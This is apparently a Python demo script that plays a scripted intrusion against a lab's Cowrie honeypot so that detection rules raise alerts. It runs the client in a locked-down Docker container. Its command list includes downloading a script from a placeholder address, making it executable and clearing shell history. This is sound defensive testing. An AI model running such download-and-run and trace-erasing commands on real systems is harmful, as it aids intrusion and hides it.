"""Break in to the laboratory's Cowrie like an attacker, so that several detection rules raise alerts.

  python infrastructure/demo/break_in.py

It guesses passwords, logs in with the public laboratory account and sends a few commands. Cowrie only simulates a system: nothing is
downloaded or run, and the address in the commands is reserved for documentation. The events and alerts are stored for good and count as
operational. A short-lived container on Cowrie's isolated network sends them. The target is fixed. See docs/demo.md.
"""

import argparse
import json
from pathlib import Path
import subprocess
import sys

from failed_logins import CLIENT, wait_for_label

HERE = Path(__file__).resolve().parent
USERS = HERE.parent / "cowrie" / "userdb.lab.txt"
GUESSES = ["synthetic-one", "synthetic-two", "synthetic-three", "synthetic-four", "synthetic-five"]
COMMANDS = [
    "uname -a",
    "whoami",
    "cat /proc/cpuinfo",
    "wget http://192.0.2.1/tool.sh",
    "chmod +x tool.sh",
    "history -c",
]


def account():
    """The only account that the laboratory's Cowrie accepts."""
    lines = [
        line.split(":", 2)
        for line in USERS.read_text(encoding="utf-8").splitlines()
        if line.strip() and not line.startswith("#")
    ]
    return {"user": lines[0][0], "password": lines[0][2]}


def command(network):
    return [
        "docker",
        "run",
        "--rm",
        "-i",
        "--pull",
        "never",
        "--network",
        network,
        "--user",
        "999:999",
        "--read-only",
        "--cap-drop",
        "ALL",
        "--security-opt",
        "no-new-privileges:true",
        "--memory",
        "128m",
        "--cpus",
        "0.5",
        "--pids-limit",
        "64",
        "--mount",
        f"type=bind,source={HERE / 'break_in_client.py'},target=/client.py,readonly",
        "--tmpfs",
        "/cowrie/cowrie-git/etc:ro,size=1m",
        "--tmpfs",
        "/cowrie/cowrie-git/var:ro,size=1m",
        "--entrypoint",
        "/cowrie/cowrie-env/bin/python3",
        CLIENT,
        "/client.py",
    ]


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument(
        "--project",
        default="hia-cowrie-lab",
        choices=["hia-cowrie-lab", "hia-setup-test"],
        help="Compose project of the laboratory",
    )
    options = parser.parse_args()
    wait_for_label(options.project)
    result = subprocess.run(
        command(f"{options.project}_cowrie_lab"),
        input=json.dumps({**account(), "guesses": GUESSES, "commands": COMMANDS}),
        text=True,
        stderr=subprocess.PIPE,
    )
    if result.returncode:
        print("The attack did not finish. Is the laboratory running?", file=sys.stderr)
    return result.returncode


if __name__ == "__main__":
    sys.exit(main())
